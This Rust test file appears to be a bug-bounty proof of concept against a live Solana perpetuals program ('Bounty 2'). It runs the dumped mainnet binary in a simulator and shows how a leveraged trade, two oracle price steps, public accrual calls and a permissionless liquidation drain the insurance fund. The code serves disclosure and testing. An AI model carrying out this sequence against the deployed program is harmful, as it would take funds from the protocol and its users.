mod common;

use common::*;
use solana_sdk::native_token::LAMPORTS_PER_SOL;
use solana_sdk::signature::Keypair;
use std::path::Path;
use std::str::FromStr;

const BOUNTY2_PROGRAM_ID: &str = "6qWZvUtfyShbxTQkwjCayk3LuGqTGJwBo2QfkePK5jdJ";
const BOUNTY2_BPF_PATH: &str = "/tmp/percolator_bounty2_mainnet.so";
const BOUNTY2_BPF_SIZE: u64 = 447_504;

const ACCOUNT_FEE: u64 = 5_882_000;
const INIT_FEE_PAYMENT: u64 = ACCOUNT_FEE + 1;
const INSURANCE_SEED: u64 = 5 * LAMPORTS_PER_SOL;
const DEPOSIT_PER_SIDE: u64 = 20 * LAMPORTS_PER_SOL;

const RAW_SOL_USD_E6_START: i64 = 138_000_000;
const RAW_SOL_USD_E6_STEP1: i64 = 131_790_000;
const RAW_SOL_USD_E6_STEP2: i64 = 125_859_450;

// In the inverted Bounty 2 market, engine price is floor(1e12 / raw SOL/USD).
// At raw 138e6, engine price is 7246. This size is just under 20x on a
// 20 SOL deposit: 53e12 * 7246 / 1e6 ~= 383.8 SOL notional.
const MAX_RISK_SIZE_Q: i128 = 53_000_000_000_000;

const PYTH_SOL_USD_FEED_ID: [u8; 32] = [
    0xef, 0x0d, 0x8b, 0x6f, 0xda, 0x2c, 0xeb, 0xa4, 0x1d, 0xa1, 0x5d, 0x40, 0x95, 0xd1, 0xda, 0x39,
    0x2a, 0x0d, 0x2f, 0x8e, 0xd0, 0xc6, 0xc7, 0xbc, 0x0f, 0x4c, 0xfa, 0xc8, 0xc2, 0x80, 0xb5, 0x6d,
];

fn write_bounty2_oracle(env: &mut TestEnv, slot: u64, raw_sol_usd_e6: i64) {
    env.svm.set_sysvar(&Clock {
        slot,
        unix_timestamp: slot as i64,
        ..Clock::default()
    });
    let data = make_pyth_data(&PYTH_SOL_USD_FEED_ID, raw_sol_usd_e6, -6, 1, slot as i64);
    for key in [env.pyth_index, env.pyth_col] {
        env.svm
            .set_account(
                key,
                Account {
                    lamports: 1_000_000,
                    data: data.clone(),
                    owner: PYTH_RECEIVER_PROGRAM_ID,
                    executable: false,
                    rent_epoch: 0,
                },
            )
            .unwrap();
    }
}

fn encode_init_market_bounty2(admin: &Pubkey, mint: &Pubkey) -> Vec<u8> {
    let mut data = vec![0u8];
    data.extend_from_slice(admin.as_ref());
    data.extend_from_slice(mint.as_ref());
    data.extend_from_slice(&PYTH_SOL_USD_FEED_ID);
    data.extend_from_slice(&60u64.to_le_bytes()); // max_staleness_secs
    data.extend_from_slice(&50u16.to_le_bytes()); // conf_filter_bps
    data.push(1u8); // invert: mark = SOL per USD
    data.extend_from_slice(&0u32.to_le_bytes()); // unit_scale
    data.extend_from_slice(&0u64.to_le_bytes()); // initial_mark_price_e6
    data.extend_from_slice(&58u128.to_le_bytes()); // maintenance_fee_per_slot

    data.extend_from_slice(&0u64.to_le_bytes()); // h_min
    data.extend_from_slice(&500u64.to_le_bytes()); // maintenance_margin_bps
    data.extend_from_slice(&500u64.to_le_bytes()); // initial_margin_bps
    data.extend_from_slice(&1u64.to_le_bytes()); // trading_fee_bps
    data.extend_from_slice(&(MAX_ACCOUNTS as u64).to_le_bytes());
    data.extend_from_slice(&(ACCOUNT_FEE as u128).to_le_bytes());
    data.extend_from_slice(&86_400u64.to_le_bytes()); // h_max
    data.extend_from_slice(&0u64.to_le_bytes()); // max_crank_staleness_slots, discarded
    data.extend_from_slice(&5u64.to_le_bytes()); // liquidation_fee_bps
    data.extend_from_slice(&50_000_000_000u128.to_le_bytes()); // liquidation_fee_cap
    data.extend_from_slice(&100u64.to_le_bytes()); // resolve_price_deviation_bps
    data.extend_from_slice(&0u128.to_le_bytes()); // min_liquidation_abs
    data.extend_from_slice(&500u128.to_le_bytes()); // min_nonzero_mm_req
    data.extend_from_slice(&600u128.to_le_bytes()); // min_nonzero_im_req
    data.extend_from_slice(&49u64.to_le_bytes()); // max_price_move_bps_per_slot

    data.extend_from_slice(&100u16.to_le_bytes()); // insurance_withdraw_max_bps
    data.extend_from_slice(&10u64.to_le_bytes()); // insurance_withdraw_cooldown_slots
    data.extend_from_slice(&432_000u64.to_le_bytes()); // permissionless_resolve_stale_slots
    data.extend_from_slice(&7_200u64.to_le_bytes()); // funding_horizon_slots
    data.extend_from_slice(&100u64.to_le_bytes()); // funding_k_bps
    data.extend_from_slice(&500i64.to_le_bytes()); // funding_max_premium_bps
    data.extend_from_slice(&1_000i64.to_le_bytes()); // funding_max_e9_per_slot
    data.extend_from_slice(&0u64.to_le_bytes()); // mark_min_fee
    data.extend_from_slice(&432_000u64.to_le_bytes()); // force_close_delay_slots
    data
}

fn init_bounty2_market(env: &mut TestEnv) {
    let admin = Keypair::from_bytes(&env.payer.to_bytes()).unwrap();
    let ix = Instruction {
        program_id: env.program_id,
        accounts: vec![
            AccountMeta::new(admin.pubkey(), true),
            AccountMeta::new(env.slab, false),
            AccountMeta::new_readonly(env.mint, false),
            AccountMeta::new(env.vault, false),
            AccountMeta::new_readonly(sysvar::clock::ID, false),
            AccountMeta::new_readonly(env.pyth_index, false),
        ],
        data: encode_init_market_bounty2(&admin.pubkey(), &env.mint),
    };
    let tx = Transaction::new_signed_with_payer(
        &[cu_ix(), ix],
        Some(&admin.pubkey()),
        &[&admin],
        env.svm.latest_blockhash(),
    );
    env.svm
        .send_transaction(tx)
        .expect("Bounty 2 InitMarket failed");
}

fn set_bounty2_tvl_cap(env: &mut TestEnv, admin: &Keypair) {
    let ix = Instruction {
        program_id: env.program_id,
        accounts: vec![
            AccountMeta::new(admin.pubkey(), true),
            AccountMeta::new(env.slab, false),
            AccountMeta::new_readonly(sysvar::clock::ID, false),
            AccountMeta::new_readonly(env.pyth_index, false),
        ],
        data: encode_update_config_with_cap(7_200, 100, 500, 1_000, 20),
    };
    let tx = Transaction::new_signed_with_payer(
        &[cu_ix(), ix],
        Some(&admin.pubkey()),
        &[admin],
        env.svm.latest_blockhash(),
    );
    env.svm
        .send_transaction(tx)
        .expect("Bounty 2 UpdateConfig failed");
}

fn exact_bounty2_env() -> TestEnv {
    let path = Path::new(BOUNTY2_BPF_PATH);
    assert!(
        path.exists(),
        "dump the live program first: solana program dump -u m {} {}",
        BOUNTY2_PROGRAM_ID,
        BOUNTY2_BPF_PATH
    );
    assert_eq!(
        std::fs::metadata(path).unwrap().len(),
        BOUNTY2_BPF_SIZE,
        "unexpected Bounty 2 BPF size"
    );
    let program_id = Pubkey::from_str(BOUNTY2_PROGRAM_ID).unwrap();
    TestEnv::new_with_program_path_and_id(path, program_id)
}

#[test]
fn exact_mainnet_bounty2_binary_catchup_accrue_drains_insurance() {
    let mut env = exact_bounty2_env();
    write_bounty2_oracle(&mut env, 100, RAW_SOL_USD_E6_START);
    init_bounty2_market(&mut env);

    let admin = Keypair::from_bytes(&env.payer.to_bytes()).unwrap();
    env.top_up_insurance(&admin, INSURANCE_SEED);
    set_bounty2_tvl_cap(&mut env, &admin);

    let long_owner = Keypair::new();
    let long_idx = env.init_user_with_fee(&long_owner, INIT_FEE_PAYMENT);
    env.deposit(&long_owner, long_idx, DEPOSIT_PER_SIDE);

    let short_owner = Keypair::new();
    let short_idx = env.init_lp_with_fee(&short_owner, INIT_FEE_PAYMENT);
    env.deposit(&short_owner, short_idx, DEPOSIT_PER_SIDE);

    let insurance_after_setup = env.read_insurance_balance();
    println!("insurance_after_setup={}", insurance_after_setup);

    env.try_trade(
        &long_owner,
        &short_owner,
        short_idx,
        long_idx,
        MAX_RISK_SIZE_Q,
    )
    .expect("max-risk TradeNoCpi open must succeed");

    let insurance_before_attack = env.read_insurance_balance();
    let long_cap_before = env.read_account_capital(long_idx);
    let short_cap_before = env.read_account_capital(short_idx);
    println!(
        "before attack: insurance={} long_cap={} short_cap={} size_q={}",
        insurance_before_attack, long_cap_before, short_cap_before, MAX_RISK_SIZE_Q
    );

    write_bounty2_oracle(&mut env, 110, RAW_SOL_USD_E6_STEP1);
    env.try_catchup_accrue()
        .expect("first public CatchupAccrue must succeed");

    write_bounty2_oracle(&mut env, 120, RAW_SOL_USD_E6_STEP2);
    env.try_catchup_accrue()
        .expect("second public CatchupAccrue must succeed");

    env.try_liquidate(short_idx)
        .expect("permissionless liquidation of the losing short must succeed");

    let insurance_after_liq = env.read_insurance_balance();
    let long_cap_after = env.read_account_capital(long_idx);
    let short_cap_after = env.read_account_capital(short_idx);
    let long_pnl_after = env.read_account_pnl(long_idx);
    let short_pnl_after = env.read_account_pnl(short_idx);
    println!(
        "after liquidation: insurance={} long_cap={} short_cap={} long_pnl={} short_pnl={}",
        insurance_after_liq, long_cap_after, short_cap_after, long_pnl_after, short_pnl_after
    );

    assert!(
        insurance_after_liq < insurance_before_attack,
        "BOUNTY 2 WIN CONDITION NOT MET: insurance did not decrease (before={}, after={})",
        insurance_before_attack,
        insurance_after_liq
    );
}
